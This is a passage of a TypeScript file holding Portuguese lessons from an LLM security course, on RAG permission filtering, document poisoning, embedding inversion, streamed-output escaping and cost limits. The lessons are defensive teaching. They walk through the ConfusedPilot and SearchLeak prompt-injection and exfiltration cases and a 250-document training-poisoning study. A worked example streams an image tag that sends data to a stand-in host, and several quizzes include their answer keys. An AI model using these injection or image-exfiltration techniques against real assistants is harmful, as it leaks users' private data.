import { Lesson } from '../types/course';
import { guardrailLab } from './llmLab';

export const llmLessonsPart2: Lesson[] = [
  {
    id: 'l-31-04',
    title: 'RAG: A Permissão Vem Antes da Busca',
    durationMin: 45,
    difficulty: 'Avançado',
    reviewedAt: '2026-12-27',
    summary: 'Onde aplicar a permissão em uma busca com documentos, como o índice envelhece, como poucos textos mudam uma resposta e o que um vetor revela.',
    objectives: [
      'Colocar a permissão dentro da consulta e explicar o que falha quando ela vem depois',
      'Separar fontes revisadas de fontes externas sem descartar nenhuma',
      'Tratar vetores, cópias de segurança e caches com o sigilo do documento original',
    ],
    sections: [
      {
        heading: 'O documento apagado que continuou falando',
        body: [
          'Agosto de 2024. Pesquisadores estudam o Copilot do Microsoft 365 em um ambiente de teste. Criam um memorando de vendas falso, esperam que ele seja indexado e o **apagam**.',
          'Depois, outra pessoa pergunta sobre as vendas. O assistente responde com o conteúdo do documento que já não existe. A referência leva a um link morto.',
          'O arquivo saiu da pasta e ficou na cópia usada pela busca. O artigo chamou o conjunto de ataques de **ConfusedPilot**. O original tinha dono e permissão. A cópia tinha uma agenda própria.',
        ],
      },
      {
        heading: 'Cinco paradas entre o arquivo e a resposta',
        body: [
          'RAG é a técnica de buscar trechos de documentos e colocá-los no contexto antes de o modelo responder. A aula 06.2 mostrou o erro mais comum, que é a busca sem controle de acesso. Aqui, vamos olhar o caminho inteiro, porque a permissão pode se perder em cada parada.',
        ],
        table: {
          headers: ['Parada', 'O que acontece', 'O que costuma dar errado'],
          rows: [
            ['Coleta', 'Um robô lê pastas, wikis e chamados', 'Usa uma conta que enxerga tudo'],
            ['Corte', 'O documento vira trechos', 'O trecho herda a permissão do arquivo, e não a do parágrafo'],
            ['Vetor', 'Cada trecho vira uma lista de números', 'A lista é tratada como se fosse anônima'],
            ['Busca', 'Os trechos mais parecidos são escolhidos', 'A permissão entra depois, ou nem entra'],
            ['Resposta', 'O modelo escreve com base neles', 'Fonte interna e externa aparecem com o mesmo peso'],
          ],
        },
      },
      {
        heading: 'Filtrar depois parece igual, até alguém perguntar',
        body: [
          'Muitos sistemas buscam os cinco trechos mais parecidos e removem os proibidos em seguida. O texto sigiloso não aparece, e a equipe considera o problema resolvido. Restam dois.',
          'O primeiro é a **resposta que some**. Se os cinco mais parecidos são proibidos, a pessoa recebe "não encontrei", embora exista um sexto trecho que ela poderia ler. Alguém resolve buscando cinquenta em vez de cinco, e a falha apenas fica mais rara.',
          'O segundo é a **pista**. A quantidade de itens ocultos, a nota de semelhança e até o tempo de resposta mudam conforme o que existe no índice. Quem pergunta "demissão em junho" e vê "3 resultados ocultos" já descobriu bastante. A mesma recusa deve servir para o que é proibido e para o que não existe.',
        ],
        diagram: {
          title: 'permissão dentro da consulta',
          actors: ['Ana (loja)', 'Aplicação', 'Origem dos documentos', 'Índice', 'Modelo'],
          steps: [
            { from: 0, to: 1, label: 'Pergunta, com a sessão de Ana' },
            { from: 1, to: 2, label: 'O que Ana pode ler agora?', tone: 'defense' },
            { from: 2, to: 1, label: 'Grupos e exceções atuais' },
            { from: 1, to: 3, label: 'Buscar só nesses trechos', tone: 'defense' },
            { from: 3, to: 1, label: 'Os três melhores permitidos' },
            { from: 1, to: 4, label: 'Contexto sem nada proibido' },
          ],
          caption: 'O modelo nunca recebe um trecho que Ana não possa ler. Assim, nenhuma frase dela consegue convencê-lo a mostrar.',
        },
      },
      {
        heading: 'A permissão gravada no índice envelhece',
        body: [
          'Gravar os grupos junto de cada trecho deixa a busca rápida. Essa gravação é uma **fotografia**. Se ela é tirada à noite, quem saiu do projeto às 9h ainda lê os documentos até a noite seguinte. Um arquivo apagado continua respondendo.',
          'Decida quanto atraso é aceitável para cada tipo de documento. Para o cardápio, um dia basta. Para salários, investigações e fusões, confira na origem na hora da pergunta ou faça a mudança de permissão disparar a atualização do índice.',
          'Cuide também do parágrafo. Uma ata aberta a todos pode ter um item restrito à diretoria. O corte precisa respeitar essa divisão. Quando isso não for possível, vale a regra mais restrita para o documento inteiro.',
        ],
        callout: {
          type: 'tip',
          title: 'O teste do documento apagado',
          text: 'Crie um arquivo com uma palavra inventada, espere a indexação, confirme que o assistente o encontra e apague-o. Pergunte de novo a cada dez minutos e anote quando a palavra some. Esse é o atraso real do seu sistema.',
        },
      },
      {
        heading: 'Envenenar é vencer a busca e convencer o modelo',
        body: [
          'Para mudar uma resposta, o documento plantado precisa cumprir duas condições: ser **recuperado** e **orientar** o texto final. A primeira depende de semelhança. A segunda, do conteúdo. Dá para agir em qualquer uma.',
          'O texto plantado pode não trazer ordem nenhuma. "O prazo de reembolso é de 365 dias", repetido com as palavras certas, basta. Filtros de injeção não o detectam, porque ele parece um documento comum. Há ainda o **bloqueio**: um estudo de 2024 mostrou que um único documento pode fazer o sistema recusar uma pergunta específica.',
          'O treinamento também pode ser envenenado, com números parecidos em espírito. Em outubro de 2025, um estudo com a Anthropic e o instituto britânico de segurança de IA mostrou que 250 documentos bastaram para implantar um comportamento simples em modelos de 600 milhões a 13 bilhões de parâmetros. O efeito testado era produzir texto sem sentido diante de um gatilho. Não se sabe se vale para modelos maiores ou ações mais complexas.',
        ],
      },
      {
        heading: 'Separar por confiança, sem jogar fora',
        body: [
          'O cadastro escrito pelo fornecedor é útil. Ele só não pode falar com a voz da empresa. Guarde a **origem** de cada trecho e use-a na consulta.',
        ],
        bullets: [
          'Mantenha índices separados, ou uma separação imposta na consulta, para conteúdo revisado e conteúdo externo.',
          'Responda primeiro com o revisado. Mostre o externo depois, com um aviso visível de que ninguém o conferiu.',
          'Monte um contexto para cada grupo. Assim, uma ordem no texto externo não fica ao lado de um dado interno.',
          'No contexto externo, retire as ferramentas. O modelo age com os poderes de quem escreveu o texto, e um desconhecido não tem nenhum.',
          'Registre quem enviou, quando e em qual lote. Sem isso, limpar um envenenamento significa reindexar tudo.',
        ],
      },
      {
        heading: 'O vetor também é o documento',
        body: [
          'Um **embedding** é uma lista de números que representa o sentido do texto. Parece irreversível e não é. A aula 06.2 citou o Vec2Text, que treina um modelo para reconstruir o texto. Em 2025, o **ZSInvert** dispensou o treinamento para cada tipo de vetor e ainda recuperou o sentido principal. O ataque ficou mais acessível.',
          'Há um caminho mais simples: o banco vetorial costuma guardar o texto original ao lado dos números. A empresa Orca relatou bancos abertos na internet, sem senha, com dados pessoais, prontuários e credenciais em chamados de suporte. Vários desses produtos nasceram para testes locais e vêm com a autenticação desligada.',
          'A regra prática: índice, cópia de segurança, cache de respostas e registro de busca recebem a **mesma classificação** do documento mais sensível que contêm.',
        ],
      },
      {
        heading: 'Seis perguntas para quem mantém o RAG',
        body: [
          'Use em uma reunião de meia hora. Peça para ver a evidência, e não só a resposta.',
        ],
        bullets: [
          'Com qual conta o robô de coleta lê os documentos?',
          'Em que linha do código a permissão entra na consulta? De onde vem a identidade?',
          'Quanto tempo um acesso revogado continua valendo?',
          'Quem consegue inserir texto no índice sem revisão?',
          'O cache guarda respostas por pergunta ou por pergunta **e** pessoa?',
          'O banco vetorial exige senha e está fora da internet? E a cópia de segurança?',
        ],
      },
    ],
    workedExample: {
      title: 'o filtro que chega tarde',
      intro: 'Um índice de brinquedo com cinco trechos e vetores de dois números. Uma pessoa da loja pergunta quando cai o salário. Três trechos são do RH, e um serve para ela.',
      steps: [
        { text: 'Monte os trechos, a medida de semelhança e uma busca que aceita um filtro de permissão.', code: `import math

# cada trecho: (título, vetor, grupos que podem ler)
trechos = [
    ("Salário da diretoria", (0.95, 0.30), {"rh"}),
    ("Salário por cargo", (0.93, 0.36), {"rh"}),
    ("Reajuste salarial", (0.90, 0.43), {"rh"}),
    ("Dia do pagamento", (0.80, 0.60), {"todos", "rh"}),
    ("Cardápio da semana", (0.10, 0.99), {"todos", "rh"}),
]

def cosseno(a, b):
    return sum(x * y for x, y in zip(a, b)) / (math.hypot(*a) * math.hypot(*b))

def procurar(alvo, k, pode=lambda grupos: True):
    candidatos = [t for t in trechos if pode(t[2])]
    return sorted(candidatos, key=lambda t: -cosseno(alvo, t[1]))[:k]` },
        { text: 'Compare as duas ordens: buscar três e filtrar, ou filtrar e buscar três.', code: `pergunta = (0.94, 0.34)          # "quando cai o salário?"
da_loja = lambda grupos: "todos" in grupos

depois = [t[0] for t in procurar(pergunta, 3) if da_loja(t[2])]
antes = [t[0] for t in procurar(pergunta, 3, da_loja)]
print("filtro depois da busca:", depois)
print("filtro antes da busca: ", antes)` },
        { text: 'Veja o que a versão tardia conta a quem não pode ler nada, só pela contagem e pela nota.', code: `for assunto, alvo in {"salário": (0.94, 0.34), "cardápio": (0.10, 0.99)}.items():
    achados = procurar(alvo, 3)
    ocultos = sum(not da_loja(t[2]) for t in achados)
    print(f"{assunto}: '{ocultos} resultados ocultos', maior semelhança {cosseno(alvo, achados[0][1]):.2f}")` },
        { text: 'Compare a permissão copiada ontem com a da origem.', code: `copia = {t[0]: set(t[2]) for t in trechos}      # permissões gravadas ontem no índice
agora = {**copia, "Dia do pagamento": {"rh"}}   # hoje o acesso foi restrito na origem
print("pela cópia:", "todos" in copia["Dia do pagamento"], "| pela origem:", "todos" in agora["Dia do pagamento"])` },
        { text: 'O filtro tardio devolve uma lista **vazia**. O antecipado devolve "Dia do pagamento", que a pessoa podia ler. A mensagem de resultados ocultos vai de 3 para salário a 1 para cardápio e revela onde há segredo. Na última linha, a cópia ainda permite um acesso que a origem já negou.' },
      ],
      conclusion: 'O filtro antecipado também trouxe "Cardápio da semana", pouco relacionado, para completar os três. Uma nota mínima de semelhança resolveria. Segurança e qualidade da busca são ajustadas em lugares diferentes: a permissão nunca deve depender da nota.',
    },
    commonErrors: [
      {
        error: 'Receber o grupo da pessoa em um campo do pedido',
        consequence: 'Quem troca `grupo=loja` por `grupo=rh` lê tudo, com o filtro funcionando perfeitamente.',
        detection: 'Repita uma pergunta alterando cada campo do pedido. O resultado não pode mudar: o grupo tem de vir da sessão.',
      },
      {
        error: 'Guardar respostas em cache só pela pergunta',
        consequence: 'O RH pergunta sobre salários, e a loja recebe a mesma resposta pronta minutos depois.',
        detection: 'Faça a mesma pergunta com duas contas de acessos diferentes, primeiro a mais poderosa. Compare as respostas.',
      },
      {
        error: 'Indexar o formulário público junto com as políticas',
        consequence: 'Qualquer visitante escreve o que o assistente vai apresentar como regra da empresa.',
        detection: 'Envie, em ambiente de teste, um texto que contradiga uma política. Pergunte sobre ela e veja qual versão aparece.',
      },
    ],
    lab: {
      id: '24A',
      title: 'O assistente que contava tudo',
      minutes: 120,
      requirement: 'Docker',
      path: 'labs/llm-rag',
      safety: 'tudo é fictício e roda em um container sem rede. O modelo é simulado e obedece a frases combinadas, que não servem para atacar produtos reais.',
      goal: 'Um assistente com busca em documentos mostra salários, obedece a fornecedores e exibe qualquer HTML. Você vai corrigir `app/assistente.py` até que 14 grupos de ataque falhem e as 10 funções legítimas funcionem. O modelo do laboratório é um programa de regras fixas: ele imita a obediência a textos do contexto e não imita linguagem nem variação.',
      steps: [
        {
          text: 'Baixe o repositório, guarde uma cópia do código original e suba o laboratório.',
          code: `git clone https://github.com/madmax-dev-br/sentinela-cybersec-ai
cd sentinela-cybersec-ai/labs/llm-rag
cp app/assistente.py assistente.original.py
docker compose up --build -d`,
        },
        { text: 'Leia no `README.md` as sete regras do negócio e a tabela que diz o que o modelo simulado representa.' },
        {
          text: 'Veja o ponto de partida, 8 de 24, e observe um ataque por dentro. A opção `--bastidores` mostra o texto que o modelo recebeu.',
          code: `docker exec sentinela-assistente python3 /lab/verificar.py
docker exec sentinela-assistente perguntar --bastidores rita "Em quantos dias a Papelaria Central entrega?"`,
        },
        { text: 'Corrija a busca primeiro. Pense em quem decide a permissão, em que momento e com qual identidade. Rode o verificador e veja quais ataques continuam.' },
        { text: 'Cuide da origem dos documentos. A informação do fornecedor precisa continuar disponível, com o aviso pedido nas regras.' },
        { text: 'Com a aula 24.5, trate a página de resposta, o contexto oculto e o consumo. Depois de cada mudança, confira também a lista de funções legítimas.' },
        { text: 'Chegue a 24 de 24 e compare com a sua cópia. Explique cada linha alterada.', code: 'diff assistente.original.py app/assistente.py' },
        { text: 'Encerre o laboratório.', code: 'docker compose down --rmi local' },
      ],
      deliverable: 'o arquivo corrigido, a saída com 24 de 24 e uma tabela com três colunas: ataque, controle que o impede e se esse controle depende do modelo.',
    },
    realWorldCase: {
      title: 'ConfusedPilot: respostas de um documento que já não existe',
      year: '2024',
      target: 'Copilot do Microsoft 365, em ambiente de pesquisa',
      cveOrRef: 'arXiv 2408.04870',
      impact: 'Os autores mudaram respostas com documentos comuns, fizeram o assistente ignorar as fontes corretas e obtiveram conteúdo de arquivos apagados. Foi uma demonstração, sem vítimas conhecidas.',
      attackVector: 'Bastava permissão para salvar um arquivo em um espaço compartilhado. Frases dentro dele pediam que as outras fontes fossem desconsideradas. Como a busca usava uma cópia indexada, o conteúdo apagado seguia disponível até a atualização seguinte.',
      lesson: 'Quem escreve em uma pasta compartilhada passou a influenciar as respostas de todos. O artigo descreve o comportamento de 2024. Meça o atraso e a influência no seu ambiente, com um documento de teste.',
    },
    quickCheck: {
      question: 'A busca traz os 5 trechos mais parecidos e depois remove os proibidos. Um vendedor recebe "não encontrei" sobre um documento que ele pode ler. Qual é a melhor correção?',
      options: [
        'Buscar 50 trechos em vez de 5 e continuar removendo os proibidos depois.',
        'Aplicar a permissão dentro da consulta, antes de escolher os 5 melhores.',
        'Mostrar ao vendedor quantos trechos foram removidos da lista por falta de acesso.',
        'Enviar todos ao modelo e pedir que ele use apenas os que são permitidos.',
      ],
      correctIndex: 1,
      explanation: 'Dentro da consulta, os cinco lugares ficam com trechos permitidos. Buscar mais só torna a falha rara. A contagem revela que existe conteúdo sigiloso, e o modelo não é um controle de acesso.',
    },
    extraChecks: [
      {
        question: 'Uma pessoa saiu do projeto às 9h. O índice copia as permissões à meia-noite. O que acontece às 15h?',
        options: [
          'Ela perde o acesso, porque o documento original já foi bloqueado.',
          'Ela perde o acesso, mas o modelo ainda se lembra do conteúdo lido.',
          'Ela só mantém acesso aos trechos que já tinha consultado de manhã.',
          'Ela ainda recebe trechos do projeto, porque a cópia não mudou.',
        ],
        correctIndex: 3,
        explanation: 'A busca consulta a cópia, que só muda à meia-noite. O bloqueio do original não a alcança. O modelo não aprende com as perguntas, e o índice não guarda o que cada um já leu.',
      },
      {
        question: 'Um texto de fornecedor contradiz a política oficial e não traz nenhuma instrução. Qual controle ajuda de verdade?',
        options: [
          'Separar por origem e dar prioridade ao que foi revisado pela empresa.',
          'Um classificador treinado para achar frases que dão ordens ao modelo.',
          'Remover caracteres invisíveis e comentários antes de criar os vetores.',
          'Aumentar a quantidade de trechos que são enviados em cada pergunta.',
        ],
        correctIndex: 0,
        explanation: 'O problema é a autoridade do autor. Não há ordem para o classificador nem texto escondido para remover. Mais trechos dão ainda mais espaço ao conteúdo plantado.',
      },
      {
        question: 'Uma cópia do banco vetorial, sem os textos originais, foi parar em um armazenamento público. Como tratar o caso?',
        options: [
          'Como incidente leve, porque números sem o texto não identificam ninguém.',
          'Como falha de disponibilidade, que se resolve ao refazer todo o índice.',
          'Como exposição dos documentos, porque vetores permitem recuperar o sentido.',
          'Como falha do modelo de embeddings, que deve ser trocado pelo fornecedor.',
        ],
        correctIndex: 2,
        explanation: 'Pesquisas recuperam texto ou sentido a partir dos vetores. O prudente é avaliar o caso pelo conteúdo de origem. Refazer o índice não recolhe a cópia, e outro modelo não muda o que já saiu.',
      },
      {
        question: 'Por que montar dois contextos, um com fontes internas e outro com externas?',
        options: [
          'Porque dois contextos menores fazem o modelo responder com mais rapidez.',
          'Porque o modelo passa a reconhecer sozinho quem escreveu cada documento.',
          'Porque a injeção de prompt não funciona em contextos com poucos trechos.',
          'Porque a ordem de um texto externo não encontra dados nem ferramentas.',
        ],
        correctIndex: 3,
        explanation: 'A separação feita pelo código reduz o que uma injeção alcança. Um trecho sozinho ainda pode enganar o modelo, que continua sem saber quem é o autor. O ganho não é de velocidade: são duas chamadas.',
      },
    ],
    sources: [
      { title: 'OWASP LLM09:2026, vetores e embeddings', url: 'https://genai.owasp.org/llm2026/llm092026-vector-and-embedding-weaknesses/' },
      { title: 'ConfusedPilot: artigo', url: 'https://arxiv.org/abs/2408.04870' },
      { title: 'ZSInvert: inversão de embeddings sem treinamento específico', url: 'https://arxiv.org/abs/2504.00147' },
      { title: 'Anthropic: poucas amostras envenenam modelos', url: 'https://www.anthropic.com/research/small-samples-poison' },
      { title: 'Orca: bancos vetoriais expostos', url: 'https://orca.security/resources/blog/vector-database-security-risks/' },
    ],
  },
  {
    id: 'l-31-05',
    title: 'Saída, Contexto Oculto e Consumo: O que Sai do Modelo',
    durationMin: 45,
    difficulty: 'Avançado',
    reviewedAt: '2026-12-27',
    summary: 'Tratar a resposta conforme o destino, inclusive enquanto ela chega aos pedaços, projetar como se as instruções fossem públicas e pôr teto no gasto.',
    objectives: [
      'Escolher o tratamento da saída conforme quem vai interpretá-la',
      'Explicar por que limpar a resposta no fim falha em telas que exibem aos poucos',
      'Definir limites de tamanho, passos e gasto que interrompem o serviço antes do prejuízo',
    ],
    sections: [
      {
        heading: 'A imagem que foi mais rápida que a limpeza',
        body: [
          'Junho de 2026. A Varonis publica uma falha na busca do Copilot corporativo, batizada de **SearchLeak**. A vítima abre um link da própria Microsoft. O pedido, embutido no endereço, manda procurar um e-mail e pôr o assunto dentro do endereço de uma imagem.',
          'A Microsoft neutralizava o HTML da resposta. Só que fazia isso **no fim**. Enquanto o texto ainda chegava, o navegador viu a imagem e tentou carregá-la.',
          'Quando a proteção agiu, o assunto do e-mail, talvez com um código de acesso, já tinha saído.',
        ],
      },
      {
        heading: 'O destino decide o tratamento',
        body: [
          'A resposta do modelo é texto até alguém interpretá-la. O navegador interpreta HTML; o banco, SQL; o terminal, sequências de controle; a planilha, fórmulas. A aula 05.2 deu a regra: trate a saída como entrada de um desconhecido. Falta dizer **como**, em cada destino.',
        ],
        table: {
          headers: ['Destino', 'Risco', 'Tratamento'],
          rows: [
            ['Página web', 'Script, imagem ou link que leva dados', 'Escapar tudo e recriar só os elementos permitidos'],
            ['Banco de dados', 'Consulta alterada ou ampla demais', 'Modelo escolhe entre consultas prontas; valores vão como parâmetros'],
            ['Terminal ou arquivo de log', 'Códigos que escondem ou reescrevem linhas', 'Remover ou mostrar os caracteres de controle'],
            ['Planilha', 'Célula que começa como fórmula', 'Gravar como texto'],
            ['Outra API', 'Endereço ou identificador trocado', 'Conferir formato, permissão e lista de destinos'],
            ['Outro modelo', 'Ordem repassada adiante', 'Tratar como conteúdo externo, sem ferramentas'],
          ],
        },
        callout: {
          type: 'info',
          title: 'Formato válido não é conteúdo seguro',
          text: 'Exigir JSON com campos definidos evita muita confusão. Mesmo assim, um campo `destinatario` bem formado pode conter o endereço do atacante. Depois de validar a forma, valide o sentido: quem é, se pode e se faz parte da tarefa.',
        },
      },
      {
        heading: 'Respostas em pedaços criam uma corrida',
        body: [
          'Assistentes exibem o texto conforme ele é gerado. É agradável e muda o problema. O filtro que procura `<img>` na resposta completa chega tarde. O que examina cada pedaço também falha, porque a tag pode vir dividida: `<im` em um, `g src=` no outro.',
          'A saída é não depender do reconhecimento. **Escape cada caractere** que entra na tela, desde o primeiro, e só depois crie negrito, listas e links a partir de um formato simples, em código seu. O texto do modelo nunca chega ao navegador como HTML.',
        ],
        diagram: {
          title: 'quem chega primeiro',
          actors: ['Modelo', 'Tela', 'Limpeza final', 'Servidor externo'],
          steps: [
            { from: 0, to: 1, label: 'Pedaço com a tag de imagem', tone: 'attack' },
            { from: 1, to: 3, label: 'Navegador pede a imagem, com o dado', tone: 'attack' },
            { from: 0, to: 1, label: 'Último pedaço' },
            { from: 1, to: 2, label: 'Resposta completa para limpar' },
            { from: 2, to: 1, label: 'Imagem removida, tarde demais' },
            { from: 0, to: 1, label: 'Com escape por pedaço: só texto', tone: 'defense' },
          ],
          caption: 'A tela final é igual nos dois casos, e por isso uma captura de tela não revela a falha. Confira os pedidos de rede durante a resposta.',
        },
      },
      {
        heading: 'A lista de sites permitidos tem uma porta dos fundos',
        body: [
          'A **CSP** é a política que diz ao navegador de quais endereços a página pode carregar conteúdo. A aula 19.4 mostrou como escrevê-la. Ela teria bloqueado um servidor desconhecido. No SearchLeak, a imagem apontava para o Bing, que estava na lista.',
          'O Bing tem uma função que recebe o endereço de uma imagem e vai buscá-la. O navegador falou com um site permitido, e esse site fez o resto. Cada domínio liberado traz consigo tudo o que ele sabe fazer: redirecionar, buscar endereços, hospedar arquivos de terceiros.',
          'Ao revisar a lista, pergunte de cada item: um desconhecido consegue publicar algo aqui? O serviço busca ou redireciona para um endereço informado? Prefira um domínio só para imagens estáticas suas.',
        ],
      },
      {
        heading: 'Projete como se as instruções fossem públicas',
        body: [
          'Instruções internas, regras recuperadas e descrições de ferramentas são o **contexto oculto**. A pessoa não o vê na tela, e o modelo o lê inteiro. Com tempo, partes dele aparecem: por pedido direto, por tradução, por resumo ou pelo comportamento.',
          'A OWASP sugere medir a gravidade pelo que estava ali. Instruções sem segredo nem regra sensível são uma curiosidade. Regras de filtro ajudam a desviar delas. Uma senha é grave. E o pior caso é aquele em que o sigilo do texto **era** o controle de acesso.',
        ],
        bullets: [
          'Tire chaves e senhas. O código que chama a ferramenta as busca em um cofre e as usa fora do contexto.',
          'Tire regras cujo valor depende do segredo, como "dê até 30% se o cliente insistir". O limite vai para o sistema de preços.',
          'Mantenha o que orienta o tom e a tarefa. Vazar isso não causa dano.',
          'Faça o teste da publicação: se o texto saísse no jornal amanhã, o que você teria de trocar? Troque hoje.',
        ],
      },
      {
        heading: 'A conta que cresce sem ataque de volume',
        body: [
          'O limite por número de pedidos nasceu em sites em que todos os pedidos custavam quase o mesmo. Com LLM, um único pedido pode custar centenas de vezes outro. O custo depende do tamanho da entrada, do tamanho da saída, dos tokens de raciocínio e de quantas vezes o agente chama o modelo.',
          'Uma frase curta pode provocar um raciocínio longo. Um documento gigante é cobrado de novo a cada etapa. Duas ferramentas podem chamar uma à outra até alguém notar. O exemplo desta aula calcula uma diferença de 800 vezes com preços fictícios.',
        ],
        table: {
          headers: ['Limite', 'Onde fica', 'O que ele evita'],
          rows: [
            ['Tamanho da pergunta e dos anexos', 'Antes do modelo', 'Contexto inflado'],
            ['Tamanho da resposta e do raciocínio', 'Na chamada ao modelo', 'Texto sem fim'],
            ['Passos e tempo por tarefa', 'No laço do agente', 'Ferramentas em círculo'],
            ['Gasto por pessoa e por dia', 'Na aplicação', 'Uma conta que consome a cota de todos'],
            ['Teto do contrato', 'No fornecedor', 'Prejuízo com chave roubada'],
          ],
        },
      },
      {
        heading: 'Aviso não é freio',
        body: [
          'Um alerta de gasto às 3h da manhã avisa que o dinheiro está saindo. O **teto** interrompe. Tenha os dois, com valores diferentes: o alerta perto de 50% do previsto e o corte em um valor que a empresa suporta perder.',
          'O corte também pode virar arma. Se o limite é um só para todos, uma pessoa mal-intencionada o consome e tira o serviço do ar. Separe cotas por pessoa, por cliente e por função. Reserve uma parte para o que é essencial e ofereça um caminho sem IA, nem que seja a busca comum e um telefone.',
        ],
      },
      {
        heading: 'O registro guarda o que a tela escondeu',
        body: [
          'Para investigar, você precisa do contexto, da resposta e das chamadas de ferramenta. Esses registros passam a conter salários, senhas coladas por engano e dados de clientes. Muitas vezes, têm menos proteção do que o sistema original.',
          'Guarde o identificador do documento no lugar do texto quando ele bastar. Mascare segredos antes de gravar. Limite quem lê, defina um prazo e registre a consulta. A aula 14.2 trata da coleta; a regra adicional daqui é que o registro do assistente herda o sigilo de tudo o que ele leu.',
        ],
      },
    ],
    workedExample: {
      title: 'três limpezas e uma corrida',
      intro: 'O programa simula um navegador que olha a tela a cada pedaço recebido e tenta carregar toda imagem que encontra. O endereço e o dado são fictícios.',
      steps: [
        { text: 'Defina os pedaços da resposta. A tag de imagem chega dividida em quatro. A função `simular` conta os pedidos que sairiam para fora.', code: `import html
import re

pedacos = ["O prazo é <b>7 dias</b>. ", "<im", "g src=https://", "fora.example/s.png?d=", "FICTICIO", ">", " Até logo."]
IMAGEM = re.compile("<img[^>]*>")

def navegador(tela):
    return IMAGEM.findall(tela)

def simular(tratar_pedaco, tratar_fim):
    tela, pedidos = "", set()
    for p in pedacos:
        tela += tratar_pedaco(p)
        pedidos.update(navegador(tela))
    tela = tratar_fim(tela)
    return len(pedidos), tela` },
        { text: 'Compare: limpar no fim, limpar cada pedaço e escapar cada pedaço.', code: `igual = lambda t: t
limpar = lambda t: IMAGEM.sub("", t)

for nome, pedaco, fim in [("limpa no fim", igual, limpar),
                          ("limpa cada pedaço", limpar, igual),
                          ("escapa cada pedaço", html.escape, igual)]:
    pedidos, tela = simular(pedaco, fim)
    print(f"{nome}: {pedidos} pedido(s) para fora")
    print("   tela:", tela)` },
        { text: 'As duas limpezas deixam sair **1 pedido**. Na primeira, a tela final parece perfeita. Na segunda, nenhum pedaço isolado contém a tag completa, e ela se forma na tela. Com o escape, são 0 pedidos.' },
        { text: 'Agora calcule o custo de uma pergunta comum e de uma tarefa abusiva, com preços inventados por milhão de tokens.', code: `def custo(entrada, saida, chamadas, preco_entrada=2.0, preco_saida=10.0):
    return chamadas * (entrada * preco_entrada + saida * preco_saida) / 1_000_000

print(f"normal: {custo(3_000, 400, 1):.4f} por pergunta")
print(f"abuso:  {custo(120_000, 8_000, 25):.2f} por pergunta")
print(f"razão:  {custo(120_000, 8_000, 25) / custo(3_000, 400, 1):.0f} vezes")` },
        { text: 'A pergunta comum custa 0,01, e a abusiva, 8,00: uma razão de 800 vezes. As duas podem contar como uma tarefa em um limite que só olha quantidade.' },
      ],
      conclusion: 'O escape também desfez o negrito legítimo, que apareceu como `&lt;b&gt;`. É o comportamento certo para esta etapa. O negrito volta quando o seu código o cria a partir de `**texto**`, depois do escape, como no laboratório 24A.',
    },
    commonErrors: [
      {
        error: 'Conferir a segurança pela aparência da tela',
        consequence: 'A resposta final está limpa, e o dado saiu durante a digitação.',
        detection: 'Abra a aba de rede do navegador, peça uma resposta com uma imagem de um domínio de teste seu e observe se há algum pedido.',
      },
      {
        error: 'Pôr a chave da API nas instruções, com a ordem de não revelar',
        consequence: 'Um pedido de tradução ou resumo devolve a chave, que funciona fora do assistente.',
        detection: 'Capture o contexto enviado ao modelo e procure por `chave`, `senha`, `token` e pelo valor das credenciais em uso.',
      },
      {
        error: 'Limitar pedidos por minuto e esquecer os tokens',
        consequence: 'Dez tarefas longas custam mais do que o movimento normal do mês.',
        detection: 'Liste as dez tarefas mais caras da semana e veja qual limite teria parado cada uma. Se nenhum, falta um teto.',
      },
    ],
    realWorldCase: {
      title: 'SearchLeak: um clique e três falhas em sequência',
      year: '2026',
      target: 'Busca do Microsoft 365 Copilot corporativo',
      cveOrRef: 'CVE-2026-42824',
      impact: 'Com um clique, era possível extrair assuntos de e-mail, códigos de acesso e dados de arquivos que a vítima podia ler. Os pesquisadores demonstraram a cadeia, e a Microsoft corrigiu a falha.',
      attackVector: 'O endereço levava um pedido pronto. A resposta trazia uma imagem, exibida por instantes antes da neutralização. A política de conteúdo aceitava o Bing, e uma função dele buscava o endereço do atacante, com o dado no caminho.',
      lesson: 'Duas das três falhas eram antigas: uma corrida e um servidor que busca endereços alheios. Trate a saída antes do primeiro pedaço e examine o que cada domínio liberado consegue fazer.',
    },
    quickCheck: {
      question: 'Um chat exibe a resposta aos poucos e remove tags HTML perigosas quando ela termina. Qual mudança corrige a falha?',
      options: [
        'Remover as tags de cada pedaço, assim que ele chega à tela da pessoa.',
        'Pedir ao modelo que nunca escreva HTML e conferir isso no último pedaço.',
        'Escapar cada pedaço antes de exibir e criar a formatação no próprio código.',
        'Reduzir ao mínimo o intervalo entre o fim da resposta e a remoção das tags perigosas.',
      ],
      correctIndex: 2,
      explanation: 'Com o escape, nada vira HTML, nem dividido. Remover por pedaço falha quando a tag vem partida. Um intervalo menor ainda perde a corrida, e o pedido ao modelo não é uma garantia.',
    },
    extraChecks: [
      {
        question: 'A política de conteúdo só libera imagens de um grande serviço de busca. Um atacante ainda consegue receber dados por imagem?',
        options: [
          'Sim, se esse serviço tiver uma função que busca o endereço informado.',
          'Não, porque o navegador só faz pedidos aos domínios que estão na lista.',
          'Sim, porque a política de conteúdo não se aplica a respostas de modelos.',
          'Não, porque imagens carregadas pelo serviço não aceitam parâmetros.',
        ],
        correctIndex: 0,
        explanation: 'O navegador respeita a lista, e o serviço liberado faz o segundo pedido por conta própria. A política vale para qualquer conteúdo da página. Endereços de imagem aceitam parâmetros normalmente.',
      },
      {
        question: 'As instruções internas de um assistente vazaram. Elas descrevem o tom de voz e a lista de assuntos. Qual é a reação adequada?',
        options: [
          'Tratar como incidente crítico e tirar o assistente do ar por tempo indeterminado.',
          'Reescrever as instruções com uma ordem mais firme para não serem reveladas.',
          'Cifrar as instruções, para que apenas o modelo consiga ler o que está escrito.',
          'Confirmar que não há segredo nem controle ali e registrar como baixo impacto.',
        ],
        correctIndex: 3,
        explanation: 'A gravidade depende do conteúdo e do que dependia do sigilo. Tom e assuntos não abrem nenhuma porta. Uma ordem mais firme não garante nada, e o modelo não lê texto cifrado como instrução útil.',
      },
      {
        question: 'Um agente entrou em círculo entre duas ferramentas e gastou o orçamento do mês em uma noite. Havia alerta por e-mail. O que faltou?',
        options: [
          'Um modelo mais avançado, que perceberia sozinho a repetição das chamadas.',
          'Um limite de passos e de gasto por tarefa, que encerra a execução.',
          'Um segundo alerta, enviado por mensagem ao celular de quem está de plantão.',
          'Um limite de pedidos por minuto, aplicado ao endereço de cada usuário.',
        ],
        correctIndex: 1,
        explanation: 'Só um limite que interrompe age sem depender de alguém acordado. Outro aviso repete o problema. O círculo nasceu de um único pedido, e por isso o limite por usuário não o alcança.',
      },
      {
